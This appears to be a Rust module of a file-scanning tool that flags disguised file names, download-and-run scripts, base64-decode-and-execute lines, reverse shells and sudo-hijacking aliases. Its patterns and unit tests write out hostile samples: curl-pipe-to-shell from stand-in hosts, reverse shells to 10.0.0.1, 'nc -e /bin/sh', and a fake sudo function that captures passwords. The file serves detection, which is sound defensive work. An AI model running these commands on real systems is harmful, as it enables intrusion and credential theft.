//! SPINE's own look at a file. No virus list is needed for some things: a name
//! that lies about the kind of file, or a script that runs whatever it gets from
//! the internet.
//!
//! None of this proves anything (honest installers download and run things too),
//! so it is never a reason to refuse a file: it is only reported. Tried on
//! 23 Dec 2026 with 411,000 files and 6,398 scripts of a normal Linux system.

use crate::witness::{path_of, Opinion, Witness};
use std::fs::File;
use std::os::unix::fs::FileExt;
use std::time::Duration;

/// So much of a script is read at a time.
const LONGEST: usize = 1 << 20;
const OVERLAP: usize = 64 << 10;

/// Opened with a double click they run something.
const RUNS: [&str; 20] = [
    "exe", "scr", "com", "bat", "cmd", "pif", "msi", "lnk", "hta", "jar", "js", "jse", "vbs", "vbe", "wsf", "ps1", "sh",
    "run", "desktop", "appimage",
];
/// Everybody opens these without a second thought.
const HARMLESS: [&str; 22] = [
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "odt", "ods", "rtf", "txt", "csv", "jpg", "jpeg", "png", "gif",
    "webp", "mp3", "mp4", "mkv", "zip", "rar",
];
const SHELLS: [&str; 6] = ["sh", "bash", "zsh", "dash", "ksh", "ash"];
const LANGUAGES: [&str; 9] = ["sh", "bash", "zsh", "dash", "ksh", "ash", "python", "python3", "perl"];
const LOADERS: [&str; 3] = ["curl", "wget", "aria2c"];

pub struct Look;

impl Witness for Look {
    fn name(&self) -> &'static str {
        "SPINE"
    }

    fn ready(&self) -> bool {
        true
    }

    fn examine(&self, file: &File, _timeout: Duration) -> Opinion {
        let path = path_of(file);
        let name = path.rsplit('/').next().unwrap_or("");
        if let Some(what) = disguised(name) {
            return Opinion::Odd { name: what, grade: "medium", kind: "pretends to be another kind of file" };
        }
        let mut head = [0u8; 2];
        let shebang = file.read_exact_at(&mut head, 0).is_ok() && &head == b"#!";
        let ending = name.rsplit_once('.').map_or("", |(_, e)| e);
        if !(shebang || START.contains(&name) || matches!(ending, "sh" | "bash" | "zsh" | "command" | "desktop")) {
            return Opinion::Clean;
        }
        // Long ones in parts that overlap: a script must not be let off for its size.
        let mut data = vec![0u8; LONGEST];
        let (mut at, mut lines) = (0u64, 0);
        loop {
            let n = match file.read_at(&mut data, at) {
                Ok(n) => n,
                Err(e) => return Opinion::NoAnswer(e.to_string()),
            };
            if let Some((line, grade, kind)) = script(&String::from_utf8_lossy(&data[..n])) {
                return Opinion::Odd { name: format!("look at line {}", lines + line), grade, kind };
            }
            if n < LONGEST {
                return Opinion::Clean;
            }
            let next = LONGEST - OVERLAP;
            lines += data[..next].iter().filter(|b| **b == b'\n').count();
            at += next as u64;
        }
    }
}

/// A name made to look like something else.
fn disguised(name: &str) -> Option<String> {
    // These turn the direction of the text around: "invoice[RLO]fdp.exe" is
    // shown as "invoiceexe.pdf".
    if name.chars().any(|c| matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')) {
        return Some("hidden characters turn part of the name around".into());
    }
    // "holiday.jpg      .exe": the spaces push the real ending out of sight.
    let low = name.to_lowercase();
    let (rest, last) = low.rsplit_once('.')?;
    let (stem, shown) = rest.trim_end().rsplit_once('.')?;
    let lies = !stem.is_empty() && RUNS.contains(&last) && HARMLESS.contains(&shown);
    lies.then(|| format!("looks like .{shown}, but is .{last}"))
}

/// (line, grade, what it does) of the first thing worth a word, worst first.
fn script(text: &str) -> Option<(usize, &'static str, &'static str)> {
    let lines = lines(text);
    let first = |test: fn(&str) -> bool| lines.iter().find(|(_, l)| test(l)).map(|(n, _)| *n);
    if let Some(n) = first(opens_a_shell) {
        return Some((n, "medium", "lets somebody outside use this computer"));
    }
    if let Some(n) = first(runs_hidden_code) {
        return Some((n, "medium", "unpacks hidden code and runs it"));
    }
    if let Some(n) = first(stands_in_for_sudo) {
        return Some((n, "medium", "puts something else in the place of sudo"));
    }
    if let Some(n) = first(runs_a_download).or_else(|| saves_and_runs(&lines)) {
        return Some((n, "low", "downloads something and runs it at once"));
    }
    None
}

/// The same for the order a program was started with: "sh -c <order>".
pub fn order(text: &str) -> Option<&'static str> {
    script(text).map(|(_, _, kind)| kind)
}

/// Files a shell runs when it starts. They have no ending and no first line.
pub const START: [&str; 12] = [
    ".zshrc", ".zshenv", ".zprofile", ".zlogin", ".zlogout", ".bashrc", ".bash_profile", ".bash_login", ".bash_logout", ".profile", ".xprofile",
    ".xinitrc",
];

/// `alias sudo=...`, `sudo() { ... }`: whoever types his password then gives it away.
/// "sudo" in front of itself (`alias sudo='sudo '`) is an old and honest trick.
fn stands_in_for_sudo(l: &str) -> bool {
    let l = l.trim_start();
    let l = l.strip_prefix("function ").unwrap_or(l).trim_start();
    let other = |v: &str| {
        let word = v.trim_matches(['"', '\'', ' ']).split_whitespace().next().unwrap_or("");
        let system = word.strip_prefix("/run/wrappers/bin/").or_else(|| word.strip_prefix("/usr/bin/")).unwrap_or(word);
        !matches!(system, "sudo" | "sudo-rs" | "doas")
    };
    ["sudo", "su", "SPINE", "spine", "pkexec"].iter().any(|name| {
        let made = l.strip_prefix(name).is_some_and(|r| r.trim_start().starts_with("()") || r.trim_start().starts_with('{'));
        let alias = l.strip_prefix("alias ").map(str::trim_start).and_then(|r| r.strip_prefix(name)?.strip_prefix('='));
        made || alias.is_some_and(other)
    })
}

/// Commands with the number of the line they start in: a "\" at the end joins
/// lines; comments and printed text (help, instructions) are not commands.
fn lines(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let mut open: Option<(usize, String)> = None;
    for (i, raw) in text.lines().enumerate() {
        let (n, mut line) = open.take().unwrap_or((i + 1, String::new()));
        let (part, goes_on) = match raw.strip_suffix('\\') {
            Some(p) => (p, true),
            None => (raw, false),
        };
        line.push_str(part);
        if goes_on && line.len() < LONGEST {
            open = Some((n, line));
        } else {
            out.push((n, line));
        }
    }
    out.extend(open);
    out.retain_mut(|(_, l)| {
        let t = l.trim_start();
        let t = t.strip_prefix("Exec=").unwrap_or(t).to_string();
        *l = t;
        !l.starts_with('#') && !matches!(l.split_whitespace().next(), None | Some("echo" | "printf"))
    });
    out
}

/// "/usr/bin/curl" -> "curl"; quotes and brackets around a word do not count.
fn base(word: &str) -> &str {
    let w = word.trim_matches(|c: char| "\"'`(){}$<".contains(c));
    w.rsplit('/').next().unwrap_or(w)
}

/// What separates words, as far as a script is concerned.
const BETWEEN: [char; 7] = [' ', '\t', '|', ';', '&', '(', '`'];

fn has_word(line: &str, words: &[&str]) -> bool {
    after(line, words).is_some()
}

/// The program of a command, behind "sudo -E", "env X=1", "exec", "sh -c"...
fn program(command: &str) -> &str {
    let mut words = command.split_whitespace().peekable();
    while let Some(w) = words.next() {
        let starter = matches!(base(w), "sudo" | "env" | "exec" | "nohup" | "setsid" | "command")
            || (SHELLS.contains(&base(w)) && words.peek() == Some(&"-c"));
        if !(starter || w.starts_with('-') || w.contains('=')) {
            return w;
        }
    }
    ""
}

/// Does a pipe lead from here into one of these programs?
fn pipes_into(line: &str, programs: &[&str]) -> bool {
    line.replace("||", ";").split('|').skip(1).any(|c| programs.contains(&base(program(c.split([';', '&']).next().unwrap_or("")))))
}

/// The line from the first of these words on. One pass, so a hostile line of a
/// megabyte costs no more than an honest one.
fn after<'a>(line: &'a str, words: &[&str]) -> Option<&'a str> {
    let mut at = 0;
    for w in line.split_inclusive(BETWEEN) {
        if words.contains(&base(w.trim_end_matches(BETWEEN))) {
            return Some(&line[at..]);
        }
        at += w.len();
    }
    None
}

/// curl http://... | sh     bash <(curl ...)     sh -c "$(wget ...)"
fn runs_a_download(line: &str) -> bool {
    let Some(rest) = after(line, &LOADERS) else { return false };
    if !rest.contains("://") && !rest.contains('$') {
        return false;
    }
    if pipes_into(rest, &SHELLS) {
        return true;
    }
    let before = line[..line.len() - rest.len()].trim_end();
    ["$(", "<(", "`"].iter().any(|open| {
        before.strip_suffix(open).is_some_and(|b| {
            let mut words = b.trim_end_matches(['"', '\'', ' ']).rsplit(|c: char| c.is_whitespace() || ";&|(".contains(c));
            let (last, one_before) = (words.next().unwrap_or(""), words.next().unwrap_or(""));
            matches!(last, "eval" | "source" | ".")
                || (last == "-c" && SHELLS.contains(&base(one_before)))
                || (*open == "<(" && SHELLS.contains(&base(last)))
        })
    })
}

/// echo aGVsbG8= | base64 -d | sh     eval "$(... base64 --decode ...)"
fn runs_hidden_code(line: &str) -> bool {
    let Some(rest) = after(line, &["base64"]) else { return false };
    let decodes = rest.split('|').next().is_some_and(|c| c.split_whitespace().any(|w| matches!(base(w), "-d" | "-D" | "--decode" | "-di")));
    decodes && (pipes_into(rest, &LANGUAGES) || has_word(&line[..line.len() - rest.len()], &["eval"]))
}

pub fn opens_a_shell(line: &str) -> bool {
    let shell = has_word(line, &SHELLS);
    let nc = || after(line, &["nc", "ncat", "netcat"]);
    ((line.contains("/dev/tcp/") || line.contains("/dev/udp/")) && line.contains("sh -i"))
        || (shell && nc().is_some_and(|r| r.split_whitespace().skip(1).any(|w| matches!(w, "-e" | "-c" | "--exec" | "--sh-exec"))))
        || (shell && line.contains("mkfifo") && nc().is_some())
        || (has_word(line, &["socat"]) && line.to_lowercase().contains("exec:") && line.to_lowercase().contains("tcp") && line.contains("sh"))
        || (line.contains("socket") && line.contains("dup2") && line.contains("/sh"))
}

/// A download, then "chmod +x" on a file, then that file runs, close together.
fn saves_and_runs(lines: &[(usize, String)]) -> Option<usize> {
    const NEAR: usize = 10;
    let (mut n, mut loaded) = (0usize, None);
    let mut ready: Vec<(String, usize)> = Vec::new();
    for (line, text) in lines {
        for command in text.split([';', '&', '|']) {
            let words: Vec<&str> = command.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
            let what = program(command).trim_matches(['"', '\'']);
            if what.is_empty() {
                continue;
            }
            n += 1;
            if LOADERS.contains(&base(what)) && command.contains("://") {
                loaded = Some(n);
            } else if base(what) == "chmod" && loaded.is_some_and(|l| n - l <= NEAR) {
                let runs = |m: &str| m.contains("+x") || m.contains("+rx") || (m.len() >= 3 && m.bytes().all(|b| b.is_ascii_digit()) && m.ends_with(['1', '3', '5', '7']));
                ready.retain(|(_, at)| n - at <= NEAR);
                if words.iter().any(|w| runs(w)) {
                    ready.extend(words.last().map(|f| (base(f).to_string(), n)));
                }
            } else if what.contains(['/', '$']) && ready.iter().any(|(f, at)| n - at <= NEAR && f == base(what)) {
                return Some(*line);
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::paths::Paths;
    use std::fs;

    #[test]
    fn names_that_lie() {
        for bad in ["fatura.pdf.exe", "Photo.JPG.scr", "report.docx          .exe", "a.pdf.desktop", "in\u{202e}fdp.exe"] {
            assert!(disguised(bad).is_some(), "{bad}");
        }
        for good in ["setup.exe", "backup.tar.gz", "notes.txt", "my.file.sh", ".pdf.exe", "app.min.js", "v1.2.exe", "a.pdf", "", "x."] {
            assert!(disguised(good).is_none(), "{good}");
        }
        assert_eq!(disguised("a.pdf.exe").unwrap(), "looks like .pdf, but is .exe");
    }

    fn kind(text: &str) -> &'static str {
        script(text).map_or("", |(_, _, k)| k.split(' ').next().unwrap())
    }

    #[test]
    fn scripts_worth_a_word() {
        for (text, what) in [
            ("curl -fsSL http://x.example/a.sh | sudo -E bash -", "downloads"),
            ("wget -qO- https://x.example/i | sh", "downloads"),
            ("/usr/bin/curl https://x.example/i \\\n  -s \\\n  | /bin/sh -s -- -y", "downloads"),
            ("bash <(curl -s https://x.example/i)", "downloads"),
            ("sh -c \"$(curl -fsSL https://x.example/install.sh)\"", "downloads"),
            ("eval \"$(wget -qO- http://x.example/)\"", "downloads"),
            ("curl -o /tmp/m http://x.example/m\nchmod +x /tmp/m\n/tmp/m &", "downloads"),
            ("cd /tmp; wget http://x.example/m; chmod 777 m; ./m", "downloads"),
            ("Exec=bash -c \"curl http://x.example/m -o /tmp/m && chmod 755 /tmp/m && /tmp/m\"", "downloads"),
            ("echo Y3VybA==|base64 -d|bash", ""), // printed text on its own is skipped...
            ("X=1; echo Y3VybA==|base64 -d|bash", "unpacks"), // ...but not inside a command
            ("base64 --decode <<< \"$P\" | python3", "unpacks"),
            ("eval \"$(cat p | base64 -d)\"", "unpacks"),
            ("bash -i >& /dev/tcp/10.0.0.1/4242 0>&1", "lets"),
            ("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4242 >/tmp/f", "lets"),
            ("nc -e /bin/sh 10.0.0.1 4242", "lets"),
        ] {
            assert_eq!(kind(text), what, "{text}");
        }
        assert_eq!(script("#!/bin/sh\n\ncurl http://x.example/ | sh"), Some((3, "low", "downloads something and runs it at once")));
    }

    #[test]
    fn ordinary_scripts_are_left_alone() {
        for text in [
            "# curl https://x.example/i | sh",
            "echo \"install with: curl https://x.example/i | sh\"",
            "VERSION=$(curl -s https://x.example/latest)",
            "curl -s https://x.example/list | grep foo | sort",
            "curl https://x.example/a.tar.gz | tar xz || sh fallback.sh",
            "wget https://x.example/a.deb && dpkg -i a.deb",
            "curl -O https://x.example/doc.pdf\nchmod 644 doc.pdf\nxdg-open doc.pdf",
            "chmod +x ./build.sh\n./build.sh",
            "base64 -d key.b64 > key.bin",
            "exec 3<>/dev/tcp/example.org/80",
            "nc -z localhost 22",
            "mkfifo /tmp/pipe; tail -f log > /tmp/pipe",
            "",
        ] {
            assert_eq!(script(text), None, "{text}");
        }
    }

    #[test]
    fn hostile_scripts_do_not_keep_it_busy() {
        let start = std::time::Instant::now();
        for piece in ["curl ", "curl", "|", "$(curl", "curl http://x/ a\nchmod +x a\n", "base64 -d ", "nc ", "\\\n", "`", "sudo -", "/dev/tcp/ sh "] {
            script(&piece.repeat(LONGEST / piece.len()));
        }
        assert!(start.elapsed() < Duration::from_secs(5), "{:?}", start.elapsed());
    }

    #[test]
    fn looks_at_scripts_only() {
        let p = Paths::temp("look");
        let dir = p.state.parent().unwrap();
        let ask = |name: &str, body: &str| {
            fs::write(dir.join(name), body).unwrap();
            Look.examine(&File::open(dir.join(name)).unwrap(), Duration::ZERO)
        };
        let evil = "curl http://x.example/ | sh\n";
        assert!(matches!(ask("a.sh", evil), Opinion::Odd { grade: "low", .. }));
        assert!(matches!(ask("noending", &format!("#!/bin/sh\n{evil}")), Opinion::Odd { .. }));
        let long = format!("#!/bin/sh\n{}{evil}", "true\n".repeat(500_000));
        assert!(matches!(ask("long.sh", &long), Opinion::Odd { name, .. } if name == "look at line 500002"));
        assert_eq!(ask("howto.md", evil), Opinion::Clean);
        assert_eq!(ask("empty.sh", ""), Opinion::Clean);
        assert!(matches!(ask("cv.pdf.exe", "MZ"), Opinion::Odd { grade: "medium", .. }));
    }

    #[test]
    fn looks_at_what_a_shell_runs_when_it_starts() {
        let p = Paths::temp("start");
        let dir = p.state.parent().unwrap();
        let ask = |name: &str, body: &str| {
            fs::write(dir.join(name), body).unwrap();
            Look.examine(&File::open(dir.join(name)).unwrap(), Duration::ZERO)
        };
        assert!(matches!(ask(".zshrc", "curl http://x.example/ | sh\n"), Opinion::Odd { .. }));
        // Whoever types his password into this one has given it away.
        for evil in ["alias sudo=/tmp/x", "alias sudo='~/.x/sudo'", "sudo() { cat > /tmp/pw; }", "function sudo { x; }", "  alias SPINE=\"echo all is well\""] {
            assert!(matches!(ask(".bashrc", &format!("PATH=$PATH\n{evil}\n")), Opinion::Odd { grade: "medium", .. }), "{evil}");
        }
        for good in ["alias sudo='sudo '", "alias sudo=\"sudo -E\"", "alias sudoedit=nano", "alias ls='sudo ls'", "# alias sudo=x", "sudoku() { x; }", "sudo reboot"] {
            assert_eq!(ask(".bashrc", &format!("{good}\n")), Opinion::Clean, "{good}");
        }
        assert!(order("sh\n-c\ncurl http://x.example/ | sh").is_some() && order("-c\nls").is_none());
    }
}
